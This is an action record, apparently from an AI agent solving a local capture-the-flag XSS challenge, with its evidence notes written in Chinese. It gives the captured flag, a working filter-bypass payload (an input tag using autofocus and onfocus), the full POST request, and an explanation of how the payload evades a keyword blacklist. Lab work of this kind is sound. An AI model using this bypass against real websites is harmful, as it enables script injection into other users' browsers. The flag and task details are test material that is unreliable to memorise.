# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: flag已获取，落档证据并上报风险

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 获取成功\n\n**Flag**: `flag{6fdb8636-6391-4863-a64a-f5d138d2ebbc}`\n\n**成功 Payload**: `\"\u003e\u003cinput autofocus onfocus=alert(/XSS/.source)\u003e`\n\n**完整请求**: POST http://127.0.0.1:32776/xss25, Content-Type: application/x-www-form-urlencoded, body: `solution=\"%3E%3Cinput+autofocus+onfocus%3Dalert%28%2FXSS%2F.source%29%3E`\n\n**绕过原理**:\n1. 服务端关键字过滤黑名单: `'`(单引号), `script`, `onerror`, `onload`\n2. `onfocus` 不在黑名单中，通过 `\u003cinput autofocus onfocus=...\u003e` 向量绕过\n3. `/XSS/.source` 构造字符串 \"XSS\" 避免单引号\n4. 服务端使用 headless browser 渲染响应页面，HTML 注入标签被浏览器解析执行\n5. `autofocus` 属性使 input 获得焦点时自动触发 `onfocus` 事件调用 `alert(/XSS/.source)` 即 `alert(\"XSS\")`\n\n**响应确认**: `success_star.png` + `Congratulations! Here is the flag: flag{6fdb8636-6391-4863-a64a-f5d138d2ebbc}`\n\n**对照验证**: 提交不含可执行 HTML 的普通字符串如 `\"hello\"` 返回固定错误模板 `Oops! You did an alert with TypeError...`，证明 `onfocus` payload 确实触发了浏览器侧 alert 执行。","human_readable_thought":"flag已获取，落档证据并上报风险","identifier":"flag_obtained_onfocus_bypass","next_movements":[{"content":"Flag已提取: flag{6fdb8636-6391-4863-a64a-f5d138d2ebbc}","id":"flag_extraction_success_confirm","op":"done"}]}
```

